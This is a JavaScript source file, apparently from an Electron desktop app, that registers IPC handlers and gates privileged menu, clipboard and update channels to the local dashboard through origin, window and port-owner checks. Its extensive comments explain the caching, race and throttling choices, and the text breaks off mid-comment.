"use strict";

const { clampBadgeCount } = require("./badge");
const {
  isLocalGatewayEnabled,
  setLocalGatewayEnabled,
} = require("./local-gateway");
const {
  DEFAULT_GLOBAL_HOTKEY,
  createSummonHandler,
  parseRecordedHotkey,
  bindGlobalHotkey: bindStoredGlobalHotkey,
  unregisterGlobalHotkey,
  currentGlobalHotkey,
  requestedGlobalHotkey,
  setGlobalHotkeyLogger,
} = require("./global-hotkey");
const { initAutoUpdate, resolveLinuxInstall } = require("./auto-update");
const { requiredUpdateChannelFor } = require("./runtime/update/policy-channel");
const { makeUpdaterLogger } = require("./update-logger");
const { createUpdateArm } = require("./runtime/update/update-arm");
const { createGatewayArm } = require("./runtime/update/gateway-arm");
const overnight = require("./runtime/update/overnight");
const { isRelaunching } = require("./relaunch-intent");
const { detectWsl2 } = require("./wsl-detection");
const { crashNoticeSummary } = require("./crash-collector");
const { PREFIX: PANE_ASSETS_PREFIX, purgeableOrigin } = require("./pane-asset-journal");
const { safeFilename } = require("./download-handler");
const { saveThemeSplash } = require("./theme-splash");
const { createRelayCrewOpener, isEndpointId } = require("./relay-crew-open");
const { requestRelayCrewToken } = require("./relay-crew-client");
const { openRelayCrewWindow, openRelayCrewPane, createTokenHolder, partitionCleared, relayPaneProcessIds } = require("./relay-crew-window");
const { collectPaneProcesses, summarizeUsage } = require("./remote-crew-usage");
const { normalizeBounds, deriveScale, scaleRect } = require("./browser-view");
const { createRelayCrewRenewal } = require("./relay-crew-renewal");
const { createRelayCrewHandoff } = require("./relay-crew-handoff");

/**
 * Register the Electron shell's renderer bridges without taking ownership of
 * either window or gateway state. Electron is injected so this boundary can be
 * exercised with a small fake runtime rather than importing the main process.
 */
function createIpcRegistrar({
  electron,
  store,
  windows,
  gateway,
  backendUrl,
  port,
  detectWsl = detectWsl2,
  crashScan = null,
  // This launch's `initNativeLogging` result; only its cause code reaches the renderer.
  nativeLoggingStatus = null,
  glog,
  // Close/reopen the Crew Companion overlay around an update install so it does
  // not float orphaned over the vanished dashboard during the quit handoff.
  // Optional and no-op by default: an updater path must never depend on the
  // companion being wired.
  closeCrewCompanionForUpdate = () => {},
  reopenCrewCompanionAfterUpdate = () => {},
  // Shared single-use registry of downloads the renderer explicitly announced,
  // consumed by the will-download handler (see download-expectations.js). When
  // absent the download:expect channel is simply not registered.
  downloadExpectations = null,
  // The terminal-app allowlist and its grant-gated launcher. Injected so the
  // channel can be exercised without probing real install paths.
  externalTerminal = require("./external-terminal"),
  // The gateway's internal secret, re-read per call (it rotates per boot). Used
  // only to redeem an external-terminal grant at this shell's own gateway.
  readInternalSecret = () => "",
  fetchFn = (url, init) => fetch(url, init),
  // The update channel this build must follow, "" when Settings decides (an oss
  // build). See runtime/update/policy-channel.js.
  getRequiredChannel = requiredUpdateChannelFor(),
  clipboardImageTimeoutMs = 1000,
  // The relay Crew opener behind `relay-crew:open`. Built on first use from the
  // injected Electron when absent; tests pass a fake.
  relayCrewOpenerOverride = null,
  // The credential chain main.js resolves for the gateway, and the cookie header
  // for a borrowed session. The updater uses them to tell a running gateway that
  // the user armed an update (best effort; see runtime/update/gateway-arm.js).
  fetchGatewayAuth = null,
  cookieHeader = null,
} = {}) {
  if (!electron) throw new Error("createIpcRegistrar: electron is required");
  if (!store) throw new Error("createIpcRegistrar: store is required");
  if (!windows) throw new Error("createIpcRegistrar: windows is required");
  if (!gateway) throw new Error("createIpcRegistrar: gateway is required");
  if (!backendUrl) throw new Error("createIpcRegistrar: backendUrl is required");
  if (!Number.isInteger(port)) throw new Error("createIpcRegistrar: port is required");
  if (typeof detectWsl !== "function") {
    throw new Error("createIpcRegistrar: detectWsl must be a function");
  }

  const {
    app,
    dialog,
    ipcMain,
    shell,
    webContents,
    clipboard,
  } = electron;
  const log = typeof glog === "function" ? glog : (() => {});

  const RESTORABLE_TEXT_FORMATS = new Set(["text/plain", "text/html", "text/rtf"]);
  const RESTORABLE_IMAGE_FORMATS = new Set(["image/png", "image/jpeg", "image/tiff", "image/bmp"]);
  // An image format counts only when readImage() can capture it as a raster.
  const isRestorableFormat = (f, hasRasterImage) =>
    RESTORABLE_TEXT_FORMATS.has(f) || (hasRasterImage && RESTORABLE_IMAGE_FORMATS.has(f));

  function snapshotClipboard() {
    const image = clipboard.readImage();
    const saved = {
      text: clipboard.readText(),
      html: clipboard.readHTML(),
      rtf: clipboard.readRTF(),
    };
    if (!image.isEmpty()) saved.image = image;
    return saved;
  }

  function restoreClipboardIfEmpty(saved) {
    if (clipboard.availableFormats().length > 0) return;
    const data = {};
    for (const [key, value] of Object.entries(saved)) if (value) data[key] = value;
    if (Object.keys(data).length > 0) clipboard.write(data);
  }

  // `replaced` lists formats only a successful copy can remove, so an image
  // counts once they are gone and the answer never reflects the prior contents.
  async function clipboardHoldsImage(replaced = []) {
    const deadline = Date.now() + clipboardImageTimeoutMs;
    for (;;) {
      const formats = clipboard.availableFormats();
      if (formats.some((f) => f.startsWith("image/"))
          && !replaced.some((f) => formats.includes(f))) return true;
      if (Date.now() >= deadline) return false;
      await new Promise((resolve) => setTimeout(resolve, 50));
    }
  }

  let shellRegistered = false;
  let updaterRegistered = false;
  let updater = null;
  // True when the gateway reports that a security policy provider owns this
  // install's updates and the Electron feed lane must stand down. Set by the
  // renderer via update:notify-policy-governed once the gateway status lands.
  let policyGoverned = false;
  // True once the dashboard has reported a verdict through update:notify-policy-governed.
  // Until then `policyGoverned` is only its initial value, which is not a verdict.
  let policyVerdictLive = false;
  // Set of webContents IDs currently reporting governance=true. Governance is
  // active as long as at least one sender is in the set; removing a sender's id
  // (on explicit false or on destroyed) clears governance only when the set
  // empties, so a second window closing does not re-enable the feed lane while
  // another window on the same bundled gateway is still governed.
  const governanceSenders = new Set();
  // Per-sender sequence counter to discard out-of-order async completions.
  // Two notifications from the same sender (e.g. false then true at startup)
  // are probed concurrently; if the probes complete in reverse order the
  // earlier continuation would overwrite the later verdict. Recording the
  // latest seq before awaiting and checking after guards this race condition.
  const senderSeq = new Map();
  // True while a native folder chooser is on screen, so a second request
  // answers "no choice" instead of stacking another dialog.
  let folderPickOpen = false;

  // Rejection-log throttle. `glog` is an unrotated synchronous
  // `fs.appendFileSync` on the MAIN thread and the gate below writes one line
  // per rejection, so an unthrottled reject path converts a remote page's
  // loop into main-thread stalls plus unbounded disk growth. The channels
  // routed through this gate are reachable with NO backpressure:
  // `dev-mode-changed` is a fire-and-forget `ipcRenderer.send`, and while
  // `app-menu:execute` answers through `ipcRenderer.invoke`, a hostile page
  // need not AWAIT it — an un-awaited invoke fired in a loop is the same
  // flood. The pre-existing gated channels self-throttle only because THEIR
  // callers await, which is a property of those call sites rather than of the
  // channel shape. The single-flight coalescer in `registerShell()`
  // below does NOT cover this: each IPC message is its own main-thread task
  // and microtasks drain between tasks, so the in-flight entry is always
  // empty when the next message lands.
  //
  // This throttles the WRITE, never the VERDICT. Every call still runs all
  // three gates and still rejects, so there is no cached `false` that could
  // strand a legitimate local user on a permanently-greyed titlebar menu —
  // the failure mode the removal of negative caching exists to prevent. Same
  // shape as the coalescer: a third option satisfying two lanes whose
  // literal asks conflicted. See the F1 finding in GPT 5.6 Review on
  // 7234d97b9 (UPHOLD-FENCED, adjudication `flagged=0`).
  //
  // Scoped here rather than inside `registerShell()` because the gate it
  // serves is itself at this scope: `registerUpdater`'s
  // `update:notify-policy-governed` runs the same three gates and its
  // rejections need the same per-sender budget.
  const REJECTION_LOG_BURST = 5;
  const REJECTION_LOG_WINDOW_MS = 60_000;
  const rejectionLogState = new WeakMap();

  // A renderer-supplied value headed for a log line. `String(value)` runs the
  // sender's own `toString`, which a hostile page can make throw, and a throw
  // there skips the rejection throttle. Render by type instead: a string is
  // cut to 64 characters, a finite number prints as itself, anything else
  // shows only its type. Control and line-break characters become `?` after
  // the cut, so the value stays on one log line and within 64 characters.
  function boundedMenuArg(value) {
    if (typeof value === "string") {
      return value.slice(0, 64).replace(/[\u0000-\u001f\u007f-\u009f\u2028\u2029]/g, "?");
    }
    if (typeof value === "number" && Number.isFinite(value)) return String(value);
    return `<${typeof value}>`;
  }

  // Keyed per WebContents so one flooding sender cannot spend another
  // window's diagnostic budget and blind an investigator to its rejects.
  function logGateRejection(wc, line) {
    // A torn-down or absent sender is a single event, not a flood vector —
    // never drop its diagnostic to a bookkeeping miss.
    if (!wc) {
      log(line);
      return;
    }
    const now = Date.now();
    let state = rejectionLogState.get(wc);
    if (!state) {
      state = { windowStart: now, written: 0, suppressed: 0 };
      rejectionLogState.set(wc, state);
    }
    if (now - state.windowStart >= REJECTION_LOG_WINDOW_MS) {
      // Report the scale before resetting, so a SUSTAINED flood — the actual
      // attack — is visible in the log at full magnitude once per window.
      // A flood that stops mid-window loses only its tail count, never the
      // fact of the rejections: the window's first `REJECTION_LOG_BURST`
      // lines were already written. The alternative, a flush timer, would
      // either hold the WebContents alive or keep the loop warm for a
      // diagnostic nicety.
      if (state.suppressed > 0) {
        log(
          `${state.suppressed} further local-dashboard gate rejections suppressed `
          + `for this sender in the last ${REJECTION_LOG_WINDOW_MS}ms`,
        );
      }
      state.windowStart = now;
      state.written = 0;
      state.suppressed = 0;
    }
    if (state.written < REJECTION_LOG_BURST) {
      state.written += 1;
      log(line);
      return;
    }
    state.suppressed += 1;
  }

  // Shared local-dashboard gate — used by both registerShell() and
  // registerUpdater() so the contract test finds a single spelling.
  // See the comment block inside registerShell() for the full rationale.
  const assertLocalDashboard = async (event, channel) => {
    let origin = "";
    try {
      origin = new URL(event.senderFrame.url).origin;
    } catch { /* about:blank, malformed URL, or torn-down frame */ }
    if (origin !== backendUrl) {
      logGateRejection(
        event.sender,
        `${channel} rejected for sender origin ${origin || "(unreadable)"}`,
      );
      throw new Error(`${channel} is restricted to the local dashboard`);
    }
    const owner = windows.windowForWebContents(event.sender);
    if (!windows.security.isGatewayLocalForWindow(owner)) {
      logGateRejection(
        event.sender,
        `${channel} rejected for a sender window without a local gateway`,
      );
      throw new Error(`${channel} is restricted to the local dashboard`);
    }
    const portOwner = await gateway.probePrimaryPortOwner();
    if (portOwner !== "kirocrew" && portOwner !== "service") {
      logGateRejection(
        event.sender,
        `${channel} rejected: :${port} held by ${portOwner}, `
        + "not this shell's gateway",
      );
      // Every caller still sees a refusal. The classified owner rides along
      // only so the app-menu gate can tell an inconclusive probe from a
      // foreign holder; the other channels ignore it and stay fail-closed.
      const refusal = new Error(`${channel} is restricted to the local dashboard`);
      refusal.portOwner = portOwner;
      throw refusal;
    }
  };

  let relayOpener = relayCrewOpenerOverride;
  const relayCrewOpener = () => {
    if (!relayOpener) {
      const { BaseWindow, BrowserWindow, WebContentsView, session } = electron;
      const windowDeps = { BaseWindow, BrowserWindow, WebContentsView, session, shell, log };
      relayOpener = createRelayCrewOpener({
        requestToken: (endpointId, signInMarker) => requestRelayCrewToken({
          backendUrl, endpointId, signInMarker, getSecret: readInternalSecret, fetchFn,
        }),
        openWindow: (opts) => openRelayCrewWindow(opts, windowDeps),
        openPane: (opts) => openRelayCrewPane(opts, windowDeps),
        createRenewal: createRelayCrewRenewal,
        createTokenHolder,
        partitionCleared,
        log,
      });
    }
    return relayOpener;
  };

  setGlobalHotkeyLogger(log);
  const summonDashboard = createSummonHandler({
    getWindow: () => (
      typeof windows.getSummonWindow === "function"
        ? windows.getSummonWindow()
        : (windows.focusedDashboardWindow() || windows.getMainWindow() || null)
    ),
    createWindow: () => windows.createMainWindow(),
    // A global shortcut fires while another app is frontmost. A fullscreen
    // tray-close hides the whole application, so unhide it before win.show();
    // then steal activation after the window has been surfaced.
    showApp: () => {
      if (process.platform === "darwin" && typeof app.show === "function") app.show();
    },
    focusApp: () => {
      if (process.platform === "darwin") app.focus({ steal: true });
    },
  });

  /**
   * Build the application menu, harden both Electron sessions, and register
   * every renderer bridge except update:*.
   *
   * This must run after app.whenReady() but before createMainWindow(): session
   * permission handlers need to exist before an untrusted view can be created.
   */
  function registerShell() {
    if (shellRegistered) return summonDashboard;

    // Session policy is window-owned because it knows which WebContents are
    // untrusted and which persistent partition hosts embedded browser pages.
    if (windows.security && typeof windows.security.configureSession === "function") {
      windows.security.configureSession();
    } else {
      // Transitional alias for callers composed against the flat façade name.
      windows.configureSessionSecurity();
    }

    // buildApplicationMenu also installs the resulting native Menu. Its click
    // callbacks stay inside the window façade, where focused-window resolution
    // and traffic-light/zoom reconciliation live.
    windows.menu.buildApplicationMenu();

    // `app-menu:execute` (and now `app-menu:items` + `dev-mode-changed`) use
    // PER-ACTION gating rather than the channel-level rejection every other
    // privileged handler below uses. Reason:
    //   - Some menu roles are dispatched with the sender's own WebContents
    //     as click(...) arguments — Electron's role dispatch reads those, so
    //     cut/copy/undo/redo/selectAll and role reload naturally scope to
    //     the sender's page.
    //   - Custom click handlers in app-menu.js resolve their targets through
    //     `focusedDashboardWebContents()` / `focusedDashboardWindow()`,
    //     which return the LOCAL user's focused window regardless of who
    //     sent the IPC. So EVERY custom-click item invoked by a remote
    //     sender reaches the LOCAL user's window, and every custom-click
    //     item that reaches for a WebContents is fenced (LOCAL_ONLY_ITEM_IDS
    //     includes reload, force-reload, zoom-*, devtools-toggle, settings,
    //     about, keep-on-top). There is no "remote-safe custom-click item"
    //     class — the assumption that page-level Reload/Zoom would be safe
    //     was retracted in the F2 fix during pre-flight review.
    // Refusing the whole channel would blank the menu in connection windows;
    // letting everything through would leak the local clipboard, mutate the
    // operator's window state, or grant DevTools to a remote sender. So we
    // classify the sender once (see `resolveSenderIsLocal` below), hand the
    // verdict down through `windows.menu.items` / `windows.menu.execute`,
    // and let the three LOCAL_ONLY_* sets in windows-menu-model.js make
    // the per-item decision. `serializeMenuItems` reflects the verdict as
    // `enabled: false` on LOCAL_ONLY rows so the renderer paints a greyed
    // label instead of a silently-refused click.
    //
    // The gate itself throwing is a diagnostic signal ("this sender was not
    // the local dashboard"), NOT an error to surface to the renderer. Every
    // reject already logs (see `logGateRejection(...)` inside assertLocalDashboard).
    // `resolveSenderIsLocal` swallows the throw and returns a boolean, so
    // menu dispatch always runs — safe items pass, LOCAL_ONLY items become
    // no-ops (or `enabled: false` on the items surface).
    //
    // Caching: the verdict is a fact about a WebContents (its origin, its
    // window's gateway, this shell's primary-port owner). Gate 3
    // (`gateway.probePrimaryPortOwner`) shells out to netstat/PowerShell on
    // Windows, so recomputing on every menu click added hundreds of ms of
    // latency to a hot path (Spock FUNC-01). Cache per WebContents and
    // invalidate on BOTH `did-start-navigation` (before commit) AND
    // `did-navigate` (after commit) — gate 1 keys off the frame origin,
    // and a same WebContents that navigates to a different origin must
    // revalidate before the new document can issue any IPC. Clearing only
    // on `did-navigate` leaves the cache holding a stale `true` between
    // the moment a navigation is requested and the moment it commits, and
    // a preload IPC dispatched during that window could reach a
    // LOCAL_ONLY leaf against the wrong origin (GPT 5.6 Review F1 on 06b1d9c4a).
    //
    // **Only `true` verdicts are cached.** `false` re-probes every call.
    // Two reasons:
    //   1. The `did-navigate` event fires only on FULL top-frame navigations,
    //      not on SPA route changes (which fire `did-navigate-in-page`). The
    //      Kiro Crew dashboard is an SPA, so its route changes would never
    //      clear this cache — a transient `false` (netstat locale hiccup,
    //      PowerShell policy timeout, one flaky probe) would grey the local
    //      user's titlebar menu for the entire session with no in-product
    //      remedy. Re-probing on every menu click is cheap when the answer
    //      is "not local", because gate 1 (origin) or gate 2 (URL match)
    //      short-circuits before the netstat/PowerShell shell-out.
    //   2. The generation counter below exists solely to protect the POSITIVE
    //      direction from a race where a WebContents navigates to a remote
    //      origin during the probe, letting stale `true` unlock LOCAL_ONLY
    //      leaves for that remote origin. The negative direction has no
    //      symmetric threat — a stale `false` refuses actions, not authorises
    //      them — so its caching adds risk without reward.
    //
    // **A cached positive also EXPIRES.** The generation counter above covers
    // the two gates that are facts about the PAGE: a navigation moves the
    // frame's origin (gate 1) and the sending window's gateway (gate 2), and
    // the listeners clear the cache when it does. Gate 3 is different in kind
    // — it is a fact about the MACHINE, the primary port's LISTEN owner — and
    // it can change with NOTHING happening to the sender. Our gateway exits,
    // releasing the socket; a foreign process or a hand-rolled `ssh -L` binds
    // that port; the page never navigates, so no listener fires, and the
    // cached `true` keeps answering for the WebContents' remaining lifetime.
    // That skips the only gate that can see a tunnel and keeps the clipboard
    // roles and devtools-toggle unlocked against a port this shell no longer
    // owns. SPA route changes fire `did-navigate-in-page` and are deliberately
    // non-clearing, so there is no recovery short of a full top-frame
    // navigation.
    //
    // A foreign listener can only take the port if OUR gateway released it
    // first — nothing else can bind while we hold the LISTEN socket — so the
    // exposure is bounded by "our gateway exited", and a short expiry bounds
    // it in time. The window is long enough that the repeat calls one menu
    // interaction produces still hit the cache, which is the whole reason the
    // cache exists (Spock FUNC-01: a probe per click added hundreds of ms to a
    // hot path). Like the rejection-log throttle above, this bounds the reuse
    // of a verdict and never the verdict itself: a `false` is still never
    // cached, so a transient probe hiccup still cannot strand a legitimate
    // local user on a permanently-greyed menu. See the F1 finding in GPT 5.6
    // Review on bd68985db (UPHOLD-FENCED, adjudication `flagged=0`).
    //
    // Ordering is load-bearing: wire the invalidation listener BEFORE the
    // first probe, and check a generation counter after the probe returns
    // before writing the cache. `assertLocalDashboard` is asynchronous
    // (netstat / PowerShell port-owner probe on Windows), so a navigation
    // completing DURING that probe would otherwise fire `did-navigate` with
    // no listener attached, the cache would then be written with the pre-
    // navigation verdict, and a remote origin would inherit `true`.
    //
    // The map holds the mint time of a positive verdict, never a bare `true`:
    // the only entries it ever carries are positives, so the timestamp IS the
    // verdict plus the one thing a reader needs to judge whether it still
    // stands.
    const POSITIVE_VERDICT_TTL_MS = 5_000;
    const senderIsLocalCache = new WeakMap();
    const senderIsLocalWired = new WeakSet();
    const senderIsLocalGeneration = new WeakMap();
    // Single-flight coalescer: if a probe is already in flight for THIS
    // WebContents, subsequent callers `await` the same promise instead of
    // launching another netstat/PowerShell. This closes the DoS vector where
    // a manual-SSH-tunnel remote page on the primary port (gates 1 and 2 pass,
    // gate 3 fails) can loop `app-menu:*` calls and, with negative caching
    // deliberately removed to avoid stranding a legitimate local user on a
    // greyed menu after a transient probe hiccup, spawn a fresh OS probe on
    // every call. Coalescing is state-free at rest — the in-flight entry is
    // deleted the instant the probe resolves — so it does not reintroduce
    // the stranding hazard the removal of negative caching was designed to
    // fix, and a legitimate next click starts a fresh probe against fresh
    // state. See the DoS finding in GPT 5.6 Review on cfa37ff95.
    //
    // The in-flight entry stores BOTH the probe promise AND the generation
    // observed when the probe was created. Joining callers apply the SAME
    // generation-equality fail-closed guard the creator does, so a
    // WebContents that navigates cross-origin mid-probe hands ALL callers
    // (creator and joiners) a `false` — not just the creator. Without this,
    // a joiner would receive the raw probe verdict and dispatch LOCAL_ONLY
    // leaves against the post-navigation (now-remote) origin. See the
    // joiner-race finding in GPT 5.6 Review and Opus 5 Review on 07e0060c5.
    const senderIsLocalInFlight = new WeakMap();

    // Extracted so creator and joiner apply IDENTICAL fail-closed logic. A
    // stale `true` from a probe that observed a pre-navigation state is
    // forced to `false` if the WebContents has since navigated — the caller
    // will re-probe against the fresh state on its next call.
    function applyGenerationGuard(wc, verdict, genAtStart) {
      const generationUnchanged =
        (senderIsLocalGeneration.get(wc) || 0) === genAtStart;
      return verdict === true && generationUnchanged;
    }

    // A port-owner probe that could not NAME a holder is not evidence of a
    // foreign one. `unknown` is the probe itself failing (netstat locale,
    // PowerShell policy timeout); `none` is the primary port briefly unbound
    // while our gateway restarts; `unidentified` is a holder netstat DID name
    // whose command line could not be read. None proves a foreign holder, so
    // none revokes the last positive this WebContents earned, and the paint path
    // keeps drawing the local user's rows enabled instead of greying them over
    // a hiccup. None proves OUR gateway holds the port either, so none
    // authorizes an action: a probe failure can coincide with a foreign
    // listener, and only a fresh `local` outcome may unlock a LOCAL_ONLY leaf.
    //
    // `unidentified` is soft HERE and hard at the adopt boundary, where
    // `holder-decision.js` refuses it alongside `foreign` because adopting
    // posts this machine's `.local_secret`. Painting a row costs nothing if it
    // is wrong -- the click is still gated -- so the two consumers can and must
    // answer the same ambiguity differently.
    const INCONCLUSIVE_PORT_OWNERS = new Set(["unknown", "none", "unidentified"]);

    // Turn a probe outcome into a verdict for THIS WebContents. Only `local`
    // authorizes. `inconclusive` refuses but leaves the last positive in place
    // for painting; `refused` also drops it, so a later inconclusive probe
    // cannot keep painting rows enabled after a foreign holder was proven.
    //
    // The kept positive is bounded, but by a FAILING PROBE and never by age
    // alone. Rows painted enabled while every click is refused is a dead menu
    // with nothing on screen to explain it, so once a probe has come back
    // inconclusive the positive survives only `INCONCLUSIVE_PAINT_GRACE_MS`
    // beyond its own window, then drops and the rows grey with the footer. The
    // grace covers a gateway restart; a probe that keeps failing longer than
    // that is shown, not hidden.
    //
    // Age on its own carries no such evidence, and bounding the PAINT by it put
    // the common case back on the probe's critical path: real menu opens are
    // minutes apart, so each one awaited a netstat/PowerShell round trip and
    // drew an empty popup for the length of it. An idle gap is not a probe
    // failure. See buluoray Blocking 1 on cb31d4f18a.
    const INCONCLUSIVE_PAINT_GRACE_MS = 30_000;

    // Set while the latest probe for this WebContents came back inconclusive;
    // cleared by the next proven `local`, and by a proven foreign holder. This
    // is what separates "we asked and could not tell" from "nobody has asked
    // recently" — a distinction the mint timestamp alone cannot make, because
    // both look identical to it.
    const senderProbeInconclusive = new WeakSet();

    // Does a last positive still stand for PAINTING? Any age qualifies: a
    // positive is revoked by navigation or by a proven foreign holder, not by
    // the clock. The only bound is a probe that has actually contradicted it.
    function positiveIsPaintable(wc) {
      if (senderIsLocalCache.get(wc) === undefined) return false;
      return !senderProbeInconclusive.has(wc) || inconclusiveGraceRemains(wc);
    }

    // Does a positive kept through an inconclusive probe have grace left?
    // Measured from the MINT time, so a run of inconclusive probes cannot
    // extend the window by restarting the clock on each one.
    function inconclusiveGraceRemains(wc) {
      const mintedAt = senderIsLocalCache.get(wc);
      return mintedAt !== undefined
        && Date.now() - mintedAt < POSITIVE_VERDICT_TTL_MS + INCONCLUSIVE_PAINT_GRACE_MS;
    }

    function settleProbeOutcome(wc, outcome) {
      if (outcome === "local") {
        senderProbeInconclusive.delete(wc);
        return true;
      }
      if (outcome === "inconclusive") {
        senderProbeInconclusive.add(wc);
        if (!inconclusiveGraceRemains(wc)) senderIsLocalCache.delete(wc);
        return false;
      }
      // `refused` — a proven foreign holder. Drop the positive outright, and
      // forget the inconclusive mark with it so a positive re-earned later
      // starts from a clean slate rather than inheriting a spent grace.
      senderIsLocalCache.delete(wc);
      senderProbeInconclusive.delete(wc);
      return false;
    }

    async function resolveSenderIsLocal(event, channel) {
      const wc = event && event.sender;
      if (!wc) return false;
      // A positive answers on its own only while it is fresh. A lapsed entry is
      // KEPT as the last positive (see settleProbeOutcome) but falls through to
      // a fresh three-gate probe, which is what re-establishes the
      // port-ownership fact nothing else can invalidate.
      const mintedAt = senderIsLocalCache.get(wc);
      if (mintedAt !== undefined && Date.now() - mintedAt < POSITIVE_VERDICT_TTL_MS) {
        return true;
      }
      const inFlight = senderIsLocalInFlight.get(wc);
      // Join ANY probe in flight for this WebContents, whatever generation it
      // started under. The condition carries no generation term, deliberately:
      // one that only joined a same-generation probe let a caller bump the
      // generation and skip the coalescer, and a remote page can bump it at
      // will with main-frame navigations. Each skip launched another
      // `classifyPortOwner` — a fresh netstat plus a PowerShell command lookup
      // per pid, with no cache or throttle beneath it — so the coalescer that
      // bounds concurrent OS probes stopped bounding anything for the one
      // caller it exists to stop. See the GPT lane DoS finding on 436aab3be4.
      //
      // Joining a stale probe is safe because no reader treats a probe outcome
      // as PERMISSION. `applyGenerationGuard` below suppresses a stale verdict,
      // and `settleProbeOutcome`'s only side effect — the
      // `senderProbeInconclusive` mark — is read solely by `positiveIsPaintable`,
      // which uses it to WITHHOLD paint. A stale mark can shorten the paint
      // grace, never extend it, so the worst a stale probe can do is grey the
      // local user's rows early. Nothing can read it into an authorisation.
      if (inFlight) {
        // Joining caller path — MUST apply the same generation guard the
        // creator does. Otherwise a navigation completing between the probe
        // START (creator's genAtStart) and the joiner receiving the verdict
        // would let a raw `true` reach a now-remote document.
        const joinerOutcome = await inFlight.promise;
        return applyGenerationGuard(wc, settleProbeOutcome(wc, joinerOutcome), inFlight.genAtStart);
      }
      // Wire the invalidation BEFORE the probe and seed the generation, so
      // any navigation that lands during the probe increments the counter
      // and the cache write below is skipped. A plain object in tests has
      // no `.on`; the listener wiring is best-effort in mid-teardown paths.
      if (!senderIsLocalWired.has(wc)) {
        senderIsLocalWired.add(wc);
        senderIsLocalGeneration.set(wc, 0);
        try {
          if (typeof wc.on === "function") {
            const invalidate = () => {
              senderIsLocalGeneration.set(
                wc,
                (senderIsLocalGeneration.get(wc) || 0) + 1,
              );
              senderIsLocalCache.delete(wc);
            };
            // Invalidate on BOTH `did-start-navigation` (before Chromium
            // commits the new document) AND `did-navigate` (after commit).
            // The start-side listener is load-bearing: `did-navigate` alone
            // leaves the cache holding a stale `true` between the moment a
            // top-frame cross-origin navigation is requested and the moment
            // it commits, so a preload IPC dispatched during the new
            // document's init could reach a LOCAL_ONLY leaf (DevTools
            // toggle, settings, clipboard) against the wrong origin. Scope
            // to real navigations only — an in-place `pushState`
            // (`isInPlace: true`) does not change the frame's origin, and
            // a sub-frame navigation (`!isMainFrame`) does not move gate 1
            // (top-frame origin) either. Both would churn the cache without
            // guarding anything.
            wc.on("did-start-navigation", (_event, _url, isInPlace, isMainFrame) => {
              if (!isMainFrame || isInPlace) return;
              invalidate();
            });
            // did-navigate remains as a defence-in-depth listener: if a
            // navigation ever completes without a matching start event
            // (Electron edge case, aborted-and-redirected chain), the
            // commit still clears the cache. Idempotent — the generation
            // counter just increments again, which is harmless.
            wc.on("did-navigate", invalidate);
          }
        } catch { /* WebContents mid-teardown */ }
      }
      const genAtStart = senderIsLocalGeneration.get(wc) || 0;
      // Publish the in-flight promise BEFORE awaiting so any concurrent call
      // that arrives during the async probe joins it rather than starting a
      // second probe. The `.finally` guarantees the entry is removed once
      // the probe resolves, regardless of the verdict — leaving a stale
      // in-flight entry would freeze subsequent probes on a resolved promise.
      const probe = (async () => {
        try {
          await assertLocalDashboard(event, channel);
          return "local";
        } catch (err) {
          // The gate already logged the reject through glog. A gate-3 refusal
          // carries the classified owner, which is what separates "could not
          // tell" from "someone else holds the port".
          if (err && INCONCLUSIVE_PORT_OWNERS.has(err.portOwner)) return "inconclusive";
          return "refused";
        }
      })();
      senderIsLocalInFlight.set(wc, { promise: probe, genAtStart });
      let outcome;
      try {
        outcome = await probe;
      } finally {
        senderIsLocalInFlight.delete(wc);
      }
      const verdict = settleProbeOutcome(wc, outcome);
      // Cache only positive verdicts, and only when no navigation completed
      // during the probe (see the header comment). A `false` re-probes on
      // the next call — cheap, and it survives a transient probe failure
      // that would otherwise strand the local user on a permanently-greyed
      // titlebar menu since SPA route changes fire `did-navigate-in-page`
      // rather than `did-navigate`. The stored value is the mint time, which
      // is what bounds how long gate 3's mutable port-ownership fact may be
      // taken on trust. Only a proven local owner mints or re-mints it; a
      // positive kept through an inconclusive probe keeps its old mint time.
      const guarded = applyGenerationGuard(wc, verdict, genAtStart);
      if (guarded) {
        senderIsLocalCache.set(wc, Date.now());
      }
      // The RETURN path also has to fail closed on the navigation race, not
      // just the cache write. A probe that started when the sender was the
      // LOCAL dashboard and finished with `verdict = true` AFTER a cross-
      // origin navigation described a WebContents state the caller has
      // already left; returning `true` for a now-remote document would
      // dispatch a LOCAL_ONLY leaf (paste, devtools-toggle) against the
      // wrong origin.
      return guarded;
    }

    // Items advertises labels only; but the enabled column reflects the
    // per-action gate so a connection window paints greyed LOCAL_ONLY rows
    // rather than enabled ones that silently no-op on click. Async only
    // because the first call on a sender WebContents warms the cache
    // through `assertLocalDashboard`; subsequent calls are synchronous.
    //
    // Painting the rows never waits on a re-probe. When this WebContents holds
    // a last positive that has merely aged out, the rows paint from it and the
    // re-probe runs in the background, so opening the menu after an idle gap
    // costs no netstat/PowerShell wait. This is safe because `items` only
    // decides how a row LOOKS: every click goes through `app-menu:execute`,
    // which never answers from a lapsed positive — it joins that same
    // in-flight probe and refuses when it finds a foreign holder. The one
    // stale paint that remains is a row drawn enabled for a single open after
    // a foreign process took the port, and clicking it is refused VISIBLY: the
    // refusal is answered back to the renderer, which refetches these rows and
    // re-paints them greyed with the footer naming the reason. The refused
    // click's own probe has by then dropped the positive, so this second call
    // takes the awaited path rather than repeating the stale answer.
    function resolveSenderIsLocalForPaint(event, channel) {
      const wc = event && event.sender;
      if (wc && positiveIsPaintable(wc)) {
        // resolveSenderIsLocal never rejects; a fresh entry returns without
        // probing, a lapsed one starts (or joins) the single-flight re-probe.
        //
        // The handler is attached anyway, and not because the invariant above
        // is in doubt. This is a DISCARDED promise in the Electron main
        // process, where an unhandled rejection is fatal to the whole app, and
        // the invariant is a property of a function several layers away that a
        // later edit can break without ever reading this line. `app-menu:execute`
        // below wraps its own async work for exactly this reason; a comment is
        // not the same protection as a handler.
        resolveSenderIsLocal(event, channel).catch((err) => {
          log(`app-menu:items background re-probe failed: ${(err && err.stack) || err}`);
        });
        return true;
      }
      return resolveSenderIsLocal(event, channel);
    }
    ipcMain.handle("app-menu:items", async (event, id) => {
      const senderIsLocal = await resolveSenderIsLocalForPaint(event, "app-menu:items");
      return windows.menu.items(event.sender, id, senderIsLocal);
    });
    // A request/response `handle`, not a fire-and-forget `send`, because the
    // ANSWER is load-bearing: a refusal is the only moment the renderer can
    // learn the rows it painted are stale, and it refetches `app-menu:items` on
    // one. That refetch is what greys the rows and renders the footer naming
    // the reason — without it a refused click is wholly silent, since a stale
    // paint sends every row `gated: false` and the footer only explains gated
    // rows. GPT 5.6 lane finding on 1f3a603c46.
    //
    // The refetch genuinely re-paints rather than repeating the stale answer:
